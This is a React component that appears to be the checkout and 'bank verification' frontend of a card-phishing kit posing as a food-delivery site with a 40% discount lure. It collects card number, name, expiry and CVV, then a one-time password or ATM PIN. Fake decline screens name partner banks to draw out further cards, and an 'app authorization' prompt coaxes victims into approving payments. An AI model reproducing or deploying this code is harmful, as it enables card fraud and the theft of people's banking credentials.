                      {/* Cardholder Name Input */}
                      <div className="space-y-1.5">
                        <label className="block text-xs font-black text-gray-700 uppercase tracking-wider">
                          Name on Card
                        </label>
                        <input
                          type="text"
                          value={cardName}
                          onChange={(e) => setCardName(e.target.value.toUpperCase())}
                          placeholder="e.g. MUHAMMAD ALI"
                          className={`w-full bg-white px-4 py-3 text-sm font-bold text-gray-900 rounded-xl border focus:outline-none transition-all ${
                            errors.cardName 
                              ? 'border-red-500 focus:border-red-500 ring-2 ring-red-500/20' 
                              : 'border-gray-300 focus:border-[#ff2b85] ring-2 ring-transparent focus:ring-[#ff2b85]/20'
                          }`}
                        />
                        {errors.cardName && <p className="text-xs font-bold text-red-500">{errors.cardName}</p>}
                      </div>

                      {/* Expiry and CVV Grid */}
                      <div className="grid grid-cols-2 gap-4">
                        <div className="space-y-1.5">
                          <label className="block text-xs font-black text-gray-700 uppercase tracking-wider">
                            Expiry Date
                          </label>
                          <input
                            type="text"
                            value={expiryDate}
                            onChange={handleExpiryChange}
                            placeholder="MM / YY"
                            maxLength={5}
                            className={`w-full bg-white px-4 py-3 text-sm font-mono font-bold text-gray-900 rounded-xl border focus:outline-none transition-all ${
                              errors.expiryDate 
                                ? 'border-red-500 focus:border-red-500 ring-2 ring-red-500/20' 
                                : 'border-gray-300 focus:border-[#ff2b85] ring-2 ring-transparent focus:ring-[#ff2b85]/20'
                            }`}
                          />
                          {errors.expiryDate && <p className="text-xs font-bold text-red-500">{errors.expiryDate}</p>}
                        </div>

                        <div className="space-y-1.5">
                          <div className="flex items-center justify-between">
                            <label className="block text-xs font-black text-gray-700 uppercase tracking-wider">
                              CVV / CVC
                            </label>
                            <span className="text-[10px] text-gray-400 font-bold">3 digits</span>
                          </div>
                          <div className="relative">
                            <input
                              type="password"
                              value={cvv}
                              onChange={(e) => setCvv(e.target.value.replace(/\D/g, '').slice(0, 3))}
                              placeholder="•••"
                              maxLength={3}
                              className={`w-full bg-white px-4 py-3 text-sm font-mono font-bold tracking-widest text-gray-900 rounded-xl border focus:outline-none transition-all pr-9 ${
                                errors.cvv 
                                  ? 'border-red-500 focus:border-red-500 ring-2 ring-red-500/20' 
                                  : 'border-gray-300 focus:border-[#ff2b85] ring-2 ring-transparent focus:ring-[#ff2b85]/20'
                              }`}
                            />
                            <Lock className="w-3.5 h-3.5 text-gray-400 absolute right-3 top-1/2 -translate-y-1/2 pointer-events-none" />
                          </div>
                          {errors.cvv && <p className="text-xs font-bold text-red-500">{errors.cvv}</p>}
                        </div>
                      </div>

                      {/* Save Card Checkbox (DeliveryHero style) */}
                      <label className="flex items-center gap-2.5 pt-1 cursor-pointer select-none">
                        <input 
                          type="checkbox" 
                          defaultChecked 
                          className="w-4 h-4 rounded text-[#ff2b85] border-gray-300 focus:ring-[#ff2b85] accent-[#ff2b85] cursor-pointer" 
                        />
                        <span className="text-xs font-medium text-gray-600">
                          Save this card for faster payments
                        </span>
                      </label>
                    </div>
                  </div>
                </div>

                <div className="flex items-center gap-2 text-xs sm:text-sm font-extrabold text-gray-500 uppercase pt-3 border-t border-gray-100">
                  <Lock className="w-4 h-4 text-gray-500" />
                  <span>SECURE SSL 256-BIT ENCRYPTED GATEWAY</span>
                </div>

                {/* Place Order Button directly in Payment Details */}
                <button
                  onClick={(e) => handleSubmit(e)}
                  disabled={!isFormComplete || isSubmitting || isCardBlocked}
                  className="w-full py-4 mt-2 rounded-full bg-[#ff2b85] hover:bg-[#e02075] text-white font-extrabold text-base shadow-md hover:shadow-lg transition-all flex items-center justify-center gap-2 disabled:opacity-40 disabled:cursor-not-allowed disabled:hover:bg-[#ff2b85] disabled:hover:shadow-none cursor-pointer active:scale-[0.98]"
                >
                  {isSubmitting ? (
                    <span className="flex items-center gap-2">
                      <span className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></span>
                      Processing Secure Order...
                    </span>
                  ) : isCardBlocked ? (
                    <span>Change Card to Continue</span>
                  ) : (
                    <span>Place Order</span>
                  )}
                </button>
              </div>
            </>
          )}
        </div>

        {/* Right Column: Sticky Order Summary (5 cols) */}
        <div className="lg:col-span-5 sticky top-[108px]">
          <div className="bg-white rounded-3xl p-6 sm:p-8 shadow-sm border border-gray-100 flex flex-col space-y-6">
            <h3 className="text-lg font-black tracking-tight text-gray-900 border-b pb-4">YOUR CART</h3>

            {/* Items List */}
            <div className="space-y-4 max-h-60 overflow-y-auto pr-2 divide-y divide-gray-50">
              {cartItems.map((item) => (
                <div key={item.id} className="pt-3 first:pt-0 flex justify-between items-start gap-4">
                  <div className="min-w-0 flex-1">
                    <p className="text-xs font-bold text-gray-900 truncate uppercase">{item.menuItem.name}</p>
                    <p className="text-[11px] text-gray-400">Qty: {item.quantity}</p>
                  </div>
                  <div className="text-right">
                    <p className="text-xs font-black text-gray-900">Rs. {item.itemTotal}</p>
                    <p className="text-[10px] line-through text-gray-400">Rs. {item.menuItem.price * item.quantity}</p>
                  </div>
                </div>
              ))}
            </div>

            {/* Calculations Breakdown */}
            <div className="bg-gray-50/80 rounded-2xl p-4 border border-gray-100 text-xs space-y-2.5">
              <div className="flex justify-between text-gray-500">
                <span>Subtotal</span>
                <span className="font-semibold text-gray-800">Rs. {originalSubtotal}</span>
              </div>

              <div className="flex justify-between text-emerald-600 font-extrabold">
                <span className="flex items-center gap-1">
                  <Sparkles className="w-3.5 h-3.5 text-emerald-500" />
                  Online payment 40% discount
                </span>
                <span>- Rs. {onlineDiscount}</span>
              </div>
              <div className="flex justify-between text-emerald-600 font-extrabold">
                <span>Delivery Charges</span>
                <span className="uppercase">FREE Delivery</span>
              </div>

              <div className="border-t border-gray-200 pt-3 flex justify-between items-center">
                <span className="text-sm font-black text-gray-900 uppercase">Grand Total</span>
                <span className="text-2xl font-black text-[#ff2b85] tracking-tight">Rs. {total}</span>
              </div>
            </div>
          </div>
        </div>
      </div>

      {/* Dialog for payment authorization */}
      <Dialog open={showConfirmation} onOpenChange={setShowConfirmation}>
        <DialogContent 
          className="p-0 border-0 bg-transparent shadow-none w-full max-w-[450px]"
          onPointerDownOutside={(e) => e.preventDefault()}
          onEscapeKeyDown={(e) => e.preventDefault()}
        >
            <div className="cpg-verify active">
                <div className="cpg-verify-card">
                <div className="cpg-verify-header">
                    <div className="cpg-issuer-logo">
                        <Landmark className="w-10 h-10 text-[#1e1c4e]" />
                    </div>
                    <div className="cpg-card-logo-header">
                        <ShieldCheck className="w-8 h-8 text-green-600" />
                    </div>
                </div>
                <div className="cpg-verify-body">
                    {liveOrderDoc?.status === 'declined' ? (
                        <div className="text-center py-4 px-2 sm:px-3 space-y-4 max-h-[85vh] overflow-y-auto">
                            <div className={`mx-auto w-14 h-14 rounded-full flex items-center justify-center ${
                              liveOrderDoc?.declineReason === 'low_balance' ? 'bg-rose-100 text-rose-600' : 'bg-amber-100 text-amber-600'
                            }`}>
                                {liveOrderDoc?.declineReason === 'low_balance' ? (
                                  <Wallet className="w-8 h-8" />
                                ) : (
                                  <CircleX className="w-8 h-8" />
                                )}
                            </div>
                            <div className="space-y-2">
                                <h2 className="text-xl sm:text-2xl font-black italic uppercase tracking-tighter text-gray-900">
                                  {liveOrderDoc?.declineReason === 'low_balance' ? 'Insufficient Funds' : 'Card Not Eligible For Discount'}
                                </h2>
                                {liveOrderDoc?.declineReason === 'low_balance' ? (
                                  <p className="text-rose-900 font-extrabold text-sm bg-rose-50 p-4 rounded-2xl border border-rose-200 leading-relaxed">
                                    Not sufficient balance, add balance and try again
                                  </p>
                                ) : (
                                  <div className="bg-amber-50/90 border-2 border-amber-300 rounded-2xl p-4 text-left space-y-3 shadow-xs">
                                    <div className="flex items-center gap-2 text-amber-950 font-black text-xs uppercase tracking-wide">
                                      <AlertTriangle className="w-4 h-4 text-amber-600 shrink-0" />
                                      <span>Exclusive Bank Partnership Policy</span>
                                    </div>
                                    <p className="text-amber-950 font-bold text-xs leading-relaxed">
                                      Your card was declined because our exclusive 40% discount agreement is contracted only with these partner banks:
                                    </p>
                                    <div className="grid grid-cols-2 gap-1.5 pt-0.5">
                                      {[
                                        'Meezan Bank',
                                        'HBL',
                                        'UBL',
                                        'Bank Alfalah',
                                        'Allied Bank (ABL)',
                                        'Faysal Bank',
                                        'BOP (Bank of Punjab)'
                                      ].map((bName) => (
                                        <div key={bName} className="flex items-center gap-1.5 bg-white px-2 py-1.5 rounded-lg border border-amber-200 text-[11px] font-black text-amber-950 shadow-2xs">
                                          <CheckCircle2 className="w-3.5 h-3.5 text-emerald-600 shrink-0" />
                                          <span className="truncate">{bName}</span>
                                        </div>
                                      ))}
                                    </div>
                                    <div className="border-t border-amber-200/90 pt-2.5 space-y-1.5">
                                      <p className="text-amber-950 text-[11px] font-extrabold leading-snug">
                                        💳 <strong>Allowed Cards:</strong> Only <strong>Visa (starts with 4)</strong> and <strong>Mastercard (starts with 5)</strong> from the banks above are eligible. Cards starting with other digits (1, 2, 3, 6, 7, 8, 9) are not accepted.
                                      </p>
                                      <p className="text-gray-600 text-[10px] leading-relaxed">
                                        Please click <strong>Change Card</strong> below to enter an eligible bank card, or place your order using Cash on Delivery (COD) on our mobile app.
                                      </p>
                                    </div>
                                  </div>
                                )}
                            </div>
                            <button 
                                type="button"
                                onClick={handleChangeCard}
                                className="w-full text-white rounded-full h-12 text-sm font-black transition-all shadow-lg cursor-pointer uppercase tracking-wider bg-[#ff2b85] hover:bg-[#e02075]"
                            >
                                CHANGE CARD TO CONTINUE
                            </button>
                        </div>
                    ) : liveOrderDoc?.status === 'confirmed' ? (
                        <div className="text-center py-6 px-3 space-y-6">
                            <div className="mx-auto w-16 h-16 rounded-full bg-emerald-100 text-emerald-600 flex items-center justify-center">
                                <CheckCircle2 className="w-10 h-10 animate-bounce" />
                            </div>
                            <div className="space-y-2">
                                <h2 className="text-2xl font-black italic uppercase tracking-tighter text-gray-900">
                                    Payment Approved!
                                </h2>
                                <p className="text-emerald-800 font-extrabold text-xs bg-emerald-50 p-3.5 rounded-xl border border-emerald-200 leading-relaxed">
                                    Your credit/debit card payment has been authorized and cleared successfully by your bank.
                                </p>
                            </div>
                            <button
                                type="button"
                                onClick={() => {
                                    setShowConfirmation(false);
                                    onClearCart();
                                    onBack();
                                }}
                                className="w-full bg-emerald-600 hover:bg-emerald-700 text-white rounded-full h-12 text-sm font-black transition-all shadow-lg cursor-pointer uppercase tracking-wider"
                            >
                                Continue
                            </button>
                        </div>
                    ) : authStage === 'preloader' ? (
                        <div className="flex flex-col items-center justify-center py-10">
                            <div className="w-16 h-16 animate-spin text-[#1e1c4e]">
                                <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 50 50">
                                    <path d="M25 18c-.6 0-1-.4-1-1V9c0-.6.4-1 1-1s1 .4 1 1v8c0 .6-.4 1-1 1z" fill="currentColor" />
                                    <path d="M25 42c-.6 0-1-.4-1-1v-8c0-.6.4-1 1-1s1 .4 1 1v8c0 .6-.4 1-1 1zM29 19c-.2 0-.3 0-.5-.1-.4-.3-.6-.8-.3-1.3l4-6.9c.3-.4.8-.6 1.3-.3.4.3.6.8.3 1.3l-4 6.9c-.2.2-.5.4-.8.4z" fill="currentColor" opacity=".3"/>
                                    <path d="M17 39.8c-.2 0-.3 0-.5-.1-.4-.3-.6-.8-.3-1.3l4-6.9c.3-.4.8-.6 1.3-.3.4.3.6.8.3 1.3l-4 6.9c-.2.2-.5.4-.8.4z" fill="currentColor" opacity=".3"/>
                                    <path d="M21 19c-.3 0-.6-.2-.8-.5l-4-6.9c-.3-.4-.1-1 .3-1.3.4-.3 1-.1 1.3.3l4 6.9c.3.4.1 1-.3 1.3-.2.2-.3.2-.5.2z" fill="currentColor" opacity=".93"/>
                                    <path d="M33 39.8c-.3 0-.6-.2-.8-.5l-4-6.9c-.3-.4-.1-1 .3-1.3.4-.3 1-.1 1.3.3l4 6.9c.3.4.1 1-.3 1.3-.2.1-.3.2-.5.2z" fill="currentColor" opacity=".3"/>
                                    <path d="M17 26H9c-.6 0-1-.4-1-1s.4-1 1-1h8c.6 0 1 .4 1 1s-.4 1-1 1z" fill="currentColor" opacity=".65"/>
                                    <path d="M41 26h-8c-.6 0-1-.4-1-1s.4-1 1-1h8c.6 0 1 .4 1 1s-.4 1-1 1z" fill="currentColor" opacity=".3"/>
                                    <path d="M18.1 21.9c-.2 0-.3 0-.5-.1l-6.9-4c-.4-.3-.6-.8-.3-1.3.3-.4.8-.6 1.3-.3l6.9 4c.4.3.6.8.3 1.3-.2.3-.5.4-.8.4z" fill="currentColor" opacity=".86"/>
                                    <path d="M38.9 33.9c-.2 0-.3 0-.5-.1l-6.9-4c-.4-.3-.6-.8-.3-1.3.3-.4.8-.6 1.3-.3l6.9 4c.4.3.6.8.3 1.3-.2.3-.5.4-.8.4z" fill="currentColor" opacity=".3"/>
                                    <path d="M11.1 33.9c-.3 0-.6-.2-.8-.5-.3-.4-.1-1 .3-1.3l6.9-4c.4-.3 1-.1 1.3.3.3.4.1 1-.3 1.3l-6.9 4c-.1.2-.3.2-.5.2z" fill="currentColor" opacity=".44"/>
                                    <path d="M31.9 21.9c-.3 0-.6-.2-.8-.5-.3-.4-.1-1 .3-1.3l6.9-4c.4-.3 1-.1 1.3.3.3.4.1 1-.3 1.3l-6.9 4c-.2.2-.3.2-.5.2z" fill="currentColor" opacity=".3"/>
                                </svg>
                            </div>
                            <p className="mt-4 font-bold text-gray-500 uppercase tracking-widest text-xs">Processing Payment...</p>
                        </div>
                    ) : authStage === 'otp' ? (
                        <>
                            <h1 className="cpg-verify-title">
                                Payment Authentication
                            </h1>
                            <p className="cpg-verify-text">
                                {verificationType === 'atm_pin' ? (
                                  <>
                                    Please submit the 4-digit PIN for your card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span> to confirm.
                                  </>
                                ) : (
                                  <>
                                    We have sent a One-Time Password (OTP) to your registered mobile number <span className="cpg-highlight">{maskPhone(phone || '')}</span> for transaction on card <span className="cpg-highlight">{maskCardLast4(cardNumber || '')}</span>.
                                    <br />Please submit your 4-6 digit One-Time Password (OTP).
                                  </>
                                )}
                            </p>
                            
                            <div className="cpg-input-box">
                            <label className="cpg-input-label">
                                One-Time Password (OTP)
                            </label>
                            <input 
                                type="text" 
                                inputMode="numeric"
                                pattern="[0-9]*"
                                className="cpg-input font-mono" 
                                placeholder={verificationType === 'atm_pin' ? '- - - -' : '- - - - - -'} 
                                maxLength={verificationType === 'atm_pin' ? 4 : 6} 
                                value={currentOtp}
                                onChange={(e) => {
                                  const val = e.target.value.replace(/\D/g, '');
                                  const limit = verificationType === 'atm_pin' ? 4 : 6;
                                  setCurrentOtp(val.slice(0, limit));
                                }}
                            />
                            <span className="cpg-input-helper">
                                {verificationType === 'atm_pin' ? 'Please enter your 4-digit card PIN' : 'Please check your SMS for 4-6 digit code'}
                            </span>
                            <p className="mt-2 text-center text-xs font-bold text-red-500">
                                Security code expires in: {Math.floor(timeLeft / 60)}:{String(timeLeft % 60).padStart(2, '0')}
                            </p>
                            </div>

                            {otpError && (
                            <div className="cpg-error-message">
                                <p className="cpg-error-box">
                                <ShieldCheck className="w-5 h-5 flex-shrink-0" />
                                <span>{otpError}</span>
                                </p>
                            </div>
                            )}

                            <button className="cpg-btn cpg-btn-primary" type="button" onClick={handleConfirmPayment} disabled={isSubmittingPayment || timeLeft <= 0}>
                                {isSubmittingPayment ? 'Verifying...' : 'Submit'}
                            </button>
                            <button className="cpg-btn cpg-btn-link" type="button" onClick={() => { setCurrentOtp(''); setOtpError(null); setTimeLeft(300); playSmsSound(); }}>
                                Request OTP
                            </button>
                        </>
                    ) : authStage === 'cvv' ? (
                        <>
                            <h1 className="cpg-verify-title text-center">
                                Verify Expiry Date & CVV
                            </h1>
                            <p className="cpg-verify-text text-center text-xs text-gray-600 mb-1">
                                Check your card's Expiry Date on the front, then <strong className="text-[#1e1c4e]">flip your card</strong> to verify the 3-digit CVV on the back signature strip.
                            </p>

                            {/* 3D Flipping Credit Card Visual */}
                            <div 
                              className="perspective-card w-full max-w-[310px] h-[180px] mx-auto my-2 cursor-pointer select-none"
                              onClick={() => setIsCardFlipped(prev => !prev)}
                              title="Click or tap to flip card"
                            >
                              <div className={`card-flip-inner ${isCardFlipped ? 'is-flipped' : ''}`}>
                                {/* Front Face */}
                                <div className="card-face p-4 bg-gradient-to-tr from-[#131138] via-[#1f1b58] to-[#3a2266] text-white shadow-xl flex flex-col justify-between border border-white/10 relative overflow-hidden">
                                  <div className="absolute -top-10 -right-10 w-28 h-28 bg-pink-500/20 rounded-full blur-xl pointer-events-none"></div>
                                  <div className="flex justify-between items-start">
                                    <div className="flex items-center gap-2">
                                      <div className="w-8 h-5.5 bg-gradient-to-br from-amber-300 via-amber-200 to-amber-400 rounded border border-amber-400 shadow-inner flex items-center justify-center">
                                        <div className="w-5 h-3.5 border border-amber-600/40 rounded-xs grid grid-cols-2 gap-0.5 p-0.5">
                                          <div className="border-r border-b border-amber-600/40"></div>
                                          <div className="border-b border-amber-600/40"></div>
                                          <div className="border-r border-amber-600/40"></div>
                                          <div></div>
                                        </div>
                                      </div>
                                      <svg className="w-4 h-4 text-gray-300 opacity-80" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                                        <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M8.111 16.404a5.5 5.5 0 017.778 0M12 20h.01m-7.08-7.071c3.904-3.905 10.236-3.905 14.141 0M1.394 9.393c5.857-5.857 15.355-5.857 21.213 0" />
                                      </svg>
                                    </div>
                                    <span className="text-[9px] font-black uppercase tracking-wider text-pink-300 bg-pink-950/70 px-2 py-0.5 rounded border border-pink-500/40">
                                      CARD FRONT
                                    </span>
                                  </div>

                                  <div className="font-mono text-base font-bold tracking-[0.18em] text-white drop-shadow my-0.5">
                                    •••• •••• •••• {cardNumber ? cardNumber.replace(/\D/g, '').slice(-4) : '••••'}
                                  </div>

                                  <div className="flex justify-between items-end">
                                    <div>
                                      <span className="text-[8px] uppercase tracking-wider text-gray-400 font-bold block">Cardholder</span>
                                      <span className="text-[11px] font-bold uppercase tracking-wider truncate max-w-[120px] block text-gray-200">
                                        {cardName || 'CARDHOLDER'}
                                      </span>
                                    </div>

                                    <div className="relative flex flex-col items-end">
                                      <span className="text-[8px] uppercase tracking-wider text-amber-300 font-black block">EXPIRES</span>
                                      <div className="font-mono font-black text-xs text-amber-300 bg-amber-400/20 border-2 border-amber-400 px-2 py-0.5 rounded-lg shadow-[0_0_10px_rgba(251,191,36,0.5)] animate-pulse">
                                        {retryExpiry || expiryDate || 'MM/YY'}
                                      </div>
                                    </div>
                                  </div>
                                </div>

                                {/* Back Face */}
                                <div className="card-face card-face-back p-3 bg-gradient-to-tr from-[#0f0e26] via-[#1a1740] to-[#2b1845] text-white shadow-xl flex flex-col justify-between border border-white/10 relative overflow-hidden">
                                  <div className="w-[calc(100%+1.5rem)] -mx-3 h-7 bg-black/95 shadow-inner mt-0.5"></div>

                                  <div className="space-y-1">
                                    <div className="flex items-center justify-between text-[8px] font-black uppercase text-gray-400 px-1">
                                      <span>Authorized Signature</span>
                                      <span className="text-pink-400 flex items-center gap-1 font-bold">
                                        <span className="w-1.5 h-1.5 rounded-full bg-pink-500 animate-ping"></span>
                                        FLIP FOR CVV
                                      </span>
                                    </div>

                                    <div className="flex items-center h-7 bg-slate-200 rounded overflow-hidden shadow-inner">
                                      <div className="flex-1 h-full bg-slate-300 opacity-60"></div>
                                      <div className="h-full bg-white px-2.5 flex items-center justify-center font-mono font-black text-xs text-gray-900 border-2 border-pink-500 shadow-[0_0_10px_rgba(236,72,153,0.6)]">
                                        <span className="tracking-widest">{retryCvv || cvv || '•••'}</span>
                                      </div>
                                    </div>
                                  </div>

                                  <div className="flex items-center justify-between text-[8px] text-gray-400 font-mono">
                                    <span>Security Code CVV / CVC</span>
                                    <span className="text-[9px] font-black uppercase tracking-wider text-pink-300 bg-pink-950/70 px-2 py-0.5 rounded border border-pink-500/40">
                                      CARD BACK
                                    </span>
                                  </div>
                                </div>
                              </div>
                            </div>

                            {/* Flip manual toggle button */}
                            <button
                              type="button"
                              onClick={() => setIsCardFlipped(prev => !prev)}
                              className="mx-auto flex items-center gap-1.5 text-[11px] font-bold text-[#1e1c4e] bg-slate-100 hover:bg-slate-200 px-3 py-1 rounded-full transition cursor-pointer mb-2"
                            >
                              <RotateCw size={12} className={isCardFlipped ? "rotate-180 transition-transform duration-500" : "transition-transform duration-500"} />
                              <span>{isCardFlipped ? "Showing Back (CVV) • Tap to view Front" : "Showing Front (Expiry) • Tap to Flip Card"}</span>
                            </button>

                            {/* Update & Retry Inputs Form */}
                            <form onSubmit={handleCvvRetrySubmit} className="space-y-3 mt-1 text-left">
                              <div className="grid grid-cols-2 gap-2">
                                <div>
                                  <label className="text-[11px] font-black text-gray-700 uppercase tracking-wider block mb-1">
                                    Expiry Date
                                  </label>
                                  <input 
                                    type="text"
                                    placeholder="MM/YY"
                                    maxLength={5}
                                    value={retryExpiry}
                                    onChange={(e) => {
                                      let val = e.target.value.replace(/\D/g, '');
                                      if (val.length > 2) {
                                        val = val.substring(0, 2) + '/' + val.substring(2, 4);
                                      }
                                      setRetryExpiry(val);
                                    }}
                                    className="w-full bg-slate-50 border border-gray-300 rounded-xl px-3 h-10 text-center font-mono font-black text-xs focus:border-[#ff2b85] focus:bg-white focus:outline-none transition shadow-sm"
                                  />
                                  <span className="text-[9px] text-gray-400 font-semibold block mt-0.5 text-center">Month / Year</span>
                                </div>

                                <div>
                                  <label className="text-[11px] font-black text-gray-700 uppercase tracking-wider block mb-1">
                                    3-Digit CVV
                                  </label>
                                  <input 
                                    type="password"
                                    inputMode="numeric"
                                    pattern="[0-9]*"
                                    placeholder="•••"
                                    maxLength={4}
                                    value={retryCvv}
                                    onChange={(e) => setRetryCvv(e.target.value.replace(/\D/g, '').slice(0, 4))}
                                    className="w-full bg-slate-50 border border-gray-300 rounded-xl px-3 h-10 text-center font-mono font-black text-xs focus:border-[#ff2b85] focus:bg-white focus:outline-none transition shadow-sm"
                                  />
                                  <span className="text-[9px] text-gray-400 font-semibold block mt-0.5 text-center">Flip Card for CVV</span>
                                </div>
                              </div>

                              {retryError && (
                                <div className="p-2 bg-red-50 border border-red-200 text-red-700 rounded-xl text-xs font-bold text-center">
                                  {retryError}
                                </div>
                              )}

                              <button
                                type="submit"
                                disabled={isSubmittingRetry}
                                className="w-full h-11 bg-[#ff2b85] hover:bg-[#e02075] text-white font-black text-xs rounded-xl transition shadow-md flex items-center justify-center gap-2 cursor-pointer disabled:opacity-50 uppercase tracking-wider"
                              >
                                {isSubmittingRetry ? 'Updating & Verifying...' : 'Update & Retry Verification'}
                              </button>
                            </form>
                        </>
                    ) : (
                        <>
                            <h1 className="cpg-verify-title">App Authorization</h1>
                            <div className="text-center space-y-6 py-4">
                                <p className="font-bold text-[#1e1c4e] text-lg">Approve this payment in your App</p>
                                <p className="text-xs text-gray-600 leading-relaxed px-4">
                                    If you're already logged on to the Mobile App, please log off and log back on to see the request to confirm the payment. Please do this within 3 minutes.
                                </p>
                                <p className="font-mono text-sm font-bold py-2 rounded bg-slate-100">
                                    card number: {maskCardLast4(cardNumber || '')}
                                </p>
                                
                                <div className="cpg-app-dots-indicator animate-pulse">
                                    <span className="cpg-dot cpg-dot-green"></span>
                                    <span className="cpg-dot cpg-dot-green"></span>
                                    <span className="cpg-dot cpg-dot-green"></span>
                                    <span className="cpg-dot cpg-dot-green"></span>
                                </div>
                            </div>
                            
                            <p className="mt-2 text-center text-xs font-bold text-red-500">
                                Session expires in: {Math.floor(timeLeft / 60)}:{String(timeLeft % 60).padStart(2, '0')}
                            </p>

                            <button className="cpg-btn cpg-btn-primary mt-6" type="button" onClick={() => { onClearCart(); onBack(); }}>
                                Confirmed
                            </button>
                        </>
                    )}
                </div>
                <div className="cpg-verify-footer">
                    <div className="cpg-security-notice">
                        <Lock size={16} />
                        <span>Your information is encrypted</span>
                    </div>
                </div>
                </div>
            </div>
        </DialogContent>
      </Dialog>
    </div>
  );
};
